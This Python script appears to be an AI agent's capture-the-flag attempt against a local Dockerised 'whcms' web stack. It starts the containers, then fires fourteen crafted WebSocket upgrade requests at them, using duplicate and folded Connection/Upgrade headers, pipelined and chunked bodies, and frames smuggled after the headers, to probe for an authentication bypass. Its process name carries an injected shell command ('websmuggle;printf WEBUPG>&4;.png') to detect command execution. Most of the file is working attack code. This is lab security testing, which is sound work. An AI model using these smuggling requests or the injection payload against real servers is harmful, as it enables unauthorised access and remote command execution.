#!/usr/bin/env python3
from __future__ import annotations

from pathlib import Path
import base64
import hashlib
import json
import os
import shutil
import socket
import sqlite3
import subprocess
import time


ATTEMPT = Path(__file__).resolve().parent
CHAL = ATTEMPT.parents[1]
OUT = ATTEMPT / "web_upgrade_smuggling_probe"
RUNTIME = OUT / "runtime"
IMAGE = "whcms-codex03-init:latest"
NAME = "whcms-codex08-web-upgrade-smuggle"
PORT = 18118
PROCESS_NAME = "websmuggle;printf WEBUPG>&4;.png"


def run(cmd, **kwargs):
    return subprocess.run(cmd, text=True, stdout=subprocess.PIPE, stderr=subprocess.PIPE, **kwargs)


def chmod_tree(root: Path):
    for p in root.rglob("*"):
        try:
            os.chmod(p, 0o777 if p.is_dir() else 0o666)
        except OSError:
            pass


def init_runtime():
    if OUT.exists():
        shutil.rmtree(OUT)
    for sub in ["data", "config", "logs", "uploads", "run"]:
        (RUNTIME / sub).mkdir(parents=True, exist_ok=True)
    seed = CHAL / "solve" / "attempt-codex-03" / "docker_runtime_samples" / "run-0"
    for rel in [
        "data/whcms.sqlite",
        "data/admin-note.txt",
        "config/uov_meta.json",
        "config/uov_public.bin",
        "logs/uov-selftest.log",
        "run/uov_private.json",
        "run/signer_secret",
    ]:
        shutil.copy2(seed / rel, RUNTIME / rel)

    # Local-only positive-control login. The probe's bypass candidates do not use this.
    conn = sqlite3.connect(RUNTIME / "data" / "whcms.sqlite")
    conn.execute(
        "update users set password_hash=? where username='reader'",
        (hashlib.sha256(b"readerpw").hexdigest(),),
    )
    conn.commit()
    conn.close()

    seeded = RUNTIME / "uploads" / "whale" / PROCESS_NAME
    seeded.mkdir(parents=True, exist_ok=True)
    (seeded / "tiny.png").write_bytes(
        bytes.fromhex(
            "89504e470d0a1a0a0000000d4948445200000001000000010802000000907753de"
            "0000000c4944415408d763f8ffff3f0005fe02fea73581e70000000049454e44ae426082"
        )
    )
    chmod_tree(OUT)


def start_stack():
    run(["docker", "rm", "-f", NAME])
    script = """
set -euo pipefail
cp /work/solve/attempt-codex-03/whws_inner/whws_inner.elf /tmp/whws_inner
chmod 755 /tmp/whws_inner
export UPLOAD_DIR=/app/uploads
export PUBLIC_KEY_PATH=/app/config/uov_public.bin
export PRIVATE_KEY_PATH=/run/whcms/uov_private.json
export SIGNER_SECRET_PATH=/run/whcms/signer_secret
export WS_SOCKET_PATH=/run/whcms/whws.sock
rm -f "$WS_SOCKET_PATH"
gosu whcms /app/bin/whcms-signer > /work/solve/attempt-codex-08/web_upgrade_smuggling_probe/signer.stdout 2> /work/solve/attempt-codex-08/web_upgrade_smuggling_probe/signer.stderr &
gosu whcms /tmp/whws_inner > /work/solve/attempt-codex-08/web_upgrade_smuggling_probe/whws.stdout 2> /work/solve/attempt-codex-08/web_upgrade_smuggling_probe/whws.stderr &
gosu whcms /app/bin/whcms-web > /work/solve/attempt-codex-08/web_upgrade_smuggling_probe/web.stdout 2> /work/solve/attempt-codex-08/web_upgrade_smuggling_probe/web.stderr &
sleep 300
""".strip()
    cmd = [
        "docker",
        "run",
        "--name",
        NAME,
        "--rm",
        "--platform",
        "linux/amd64",
        "-p",
        f"127.0.0.1:{PORT}:3000",
        "-v",
        f"{CHAL}:/work",
        "-v",
        f"{RUNTIME / 'data'}:/app/data",
        "-v",
        f"{RUNTIME / 'config'}:/app/config",
        "-v",
        f"{RUNTIME / 'logs'}:/app/logs",
        "-v",
        f"{RUNTIME / 'uploads'}:/app/uploads",
        "-v",
        f"{RUNTIME / 'run'}:/run/whcms",
        "--entrypoint",
        "/bin/bash",
        IMAGE,
        "-lc",
        script,
    ]
    proc = subprocess.Popen(
        cmd,
        stdout=(OUT / "docker.stdout").open("wb"),
        stderr=(OUT / "docker.stderr").open("wb"),
    )
    for _ in range(120):
        try:
            with socket.create_connection(("127.0.0.1", PORT), timeout=0.3) as s:
                s.sendall(b"GET / HTTP/1.1\r\nHost: x\r\nConnection: close\r\n\r\n")
                if b"200 OK" in s.recv(4096):
                    return proc
        except OSError:
            pass
        if proc.poll() is not None:
            break
        time.sleep(0.25)
    raise RuntimeError("web stack did not become ready")


def ws_key(label: str) -> str:
    return base64.b64encode(hashlib.md5(label.encode()).digest()).decode()


def frame_text(msg: str, mask: bytes = b"Cod8") -> bytes:
    data = msg.encode()
    if len(data) < 126:
        hdr = bytes([0x81, 0x80 | len(data)])
    elif len(data) < 65536:
        hdr = bytes([0x81, 0x80 | 126]) + len(data).to_bytes(2, "big")
    else:
        hdr = bytes([0x81, 0x80 | 127]) + len(data).to_bytes(8, "big")
    enc = bytes(b ^ mask[i % 4] for i, b in enumerate(data))
    return hdr + mask + enc


def recv_some(sock: socket.socket, deadline: float) -> bytes:
    chunks = []
    while time.time() < deadline:
        try:
            chunk = sock.recv(4096)
        except socket.timeout:
            continue
        if not chunk:
            break
        chunks.append(chunk)
        if sum(len(c) for c in chunks) > 65536:
            break
    return b"".join(chunks)


def split_http(raw: bytes):
    marker = raw.find(b"\r\n\r\n")
    if marker < 0:
        return raw, b""
    return raw[: marker + 4], raw[marker + 4 :]


def decode_ws_frames(buf: bytes):
    out = []
    i = 0
    while i + 2 <= len(buf):
        b1, b2 = buf[i], buf[i + 1]
        i += 2
        masked = bool(b2 & 0x80)
        n = b2 & 0x7F
        if n == 126:
            if i + 2 > len(buf):
                break
            n = int.from_bytes(buf[i : i + 2], "big")
            i += 2
        elif n == 127:
            if i + 8 > len(buf):
                break
            n = int.from_bytes(buf[i : i + 8], "big")
            i += 8
        mask = b""
        if masked:
            if i + 4 > len(buf):
                break
            mask = buf[i : i + 4]
            i += 4
        if i + n > len(buf):
            break
        payload = buf[i : i + n]
        i += n
        if mask:
            payload = bytes(b ^ mask[j % 4] for j, b in enumerate(payload))
        out.append(
            {
                "fin": bool(b1 & 0x80),
                "opcode": b1 & 0x0F,
                "payload": payload.decode("utf-8", "replace"),
            }
        )
    return out


def try_case(label: str, request: bytes, send_frames: bool = True):
    with socket.create_connection(("127.0.0.1", PORT), timeout=2) as s:
        s.settimeout(0.25)
        s.sendall(request)
        raw = recv_some(s, time.time() + 0.5)
        head, rest = split_http(raw)
        accepted = b" 101 " in head.split(b"\r\n", 1)[0]
        extra = b""
        if accepted and send_frames:
            for msg in [
                json.dumps({"type": "process", "name": PROCESS_NAME}, separators=(",", ":")),
                json.dumps({"type": "auth", "token": ""}, separators=(",", ":")),
                json.dumps({"type": "process", "name": PROCESS_NAME}, separators=(",", ":")),
            ]:
                s.sendall(frame_text(msg))
                extra += recv_some(s, time.time() + 0.5)
        frames = decode_ws_frames(rest + extra)
        return {
            "label": label,
            "accepted_101": accepted,
            "http_prefix": head[:500].decode("utf-8", "replace"),
            "raw_after_http_hex_prefix": (rest + extra)[:300].hex(),
            "frames": frames,
            "process_ok": any('"process","ok":true' in f["payload"] or "WEBUPG" in f["payload"] for f in frames),
        }


def req(target: str, headers: list[tuple[str, str]], tail: bytes = b"") -> bytes:
    lines = [f"GET {target} HTTP/1.1", *[f"{k}: {v}" for k, v in headers], "", ""]
    return "\r\n".join(lines).encode() + tail


def main():
    init_runtime()
    proc = None
    cases = []
    base_headers = [
        ("Host", "x"),
        ("Upgrade", "websocket"),
        ("Connection", "Upgrade"),
        ("Sec-WebSocket-Key", ws_key("base")),
        ("Sec-WebSocket-Version", "13"),
    ]
    first_frame = frame_text(json.dumps({"type": "process", "name": PROCESS_NAME}, separators=(",", ":")))
    pipelined_http = b"GET /dashboard HTTP/1.1\r\nHost: x\r\nConnection: close\r\n\r\n"
    cases.extend(
        [
            ("normal_ws_no_auth", req("/ws", base_headers), True),
            ("upgrade_on_dashboard_path", req("/dashboard", base_headers), True),
            ("upgrade_absolute_uri", req(f"http://127.0.0.1:{PORT}/ws", base_headers), True),
            ("duplicate_connection_keepalive_first", req("/ws", [("Host", "x"), ("Connection", "keep-alive"), *base_headers[1:]]), True),
            ("duplicate_connection_upgrade_first", req("/ws", [*base_headers, ("Connection", "keep-alive")]), True),
            ("duplicate_upgrade_h2c_first", req("/ws", [("Host", "x"), ("Upgrade", "h2c"), *base_headers[2:]]), True),
            ("duplicate_upgrade_ws_first", req("/ws", [*base_headers, ("Upgrade", "h2c")]), True),
            ("bad_version_with_ws_headers", req("/ws", [*base_headers[:-1], ("Sec-WebSocket-Version", "12")]), True),
            ("missing_version", req("/ws", base_headers[:-1]), True),
            ("pipeline_after_headers", req("/ws", base_headers, pipelined_http), True),
            ("ws_frame_in_header_tail", req("/ws", base_headers, first_frame), True),
            ("content_length_body_before_ws", req("/ws", [*base_headers, ("Content-Length", str(len(first_frame)))], first_frame), True),
            ("chunked_body_before_ws", req("/ws", [*base_headers, ("Transfer-Encoding", "chunked")], b"5\r\nhello\r\n0\r\n\r\n"), True),
            ("obs_fold_connection", req("/ws", [("Host", "x"), ("Connection", "keep-alive,\r\n Upgrade"), *base_headers[1:2], *base_headers[3:]]), True),
        ]
    )
    try:
        proc = start_stack()
        rows = []
        for label, raw, send_frames in cases:
            try:
                rows.append(try_case(label, raw, send_frames))
            except Exception as e:
                rows.append({"label": label, "error": repr(e)})
        summary = {
            "case_count": len(rows),
            "accepted": [r["label"] for r in rows if r.get("accepted_101")],
            "process_ok": [r["label"] for r in rows if r.get("process_ok")],
            "rows": rows,
        }
        (OUT / "summary.json").write_text(json.dumps(summary, indent=2) + "\n")
        (OUT / "rows.jsonl").write_text("\n".join(json.dumps(r) for r in rows) + "\n")
        print(json.dumps({k: v for k, v in summary.items() if k != "rows"}, indent=2))
    finally:
        run(["docker", "rm", "-f", NAME])
        if proc and proc.poll() is None:
            proc.kill()


if __name__ == "__main__":
    main()
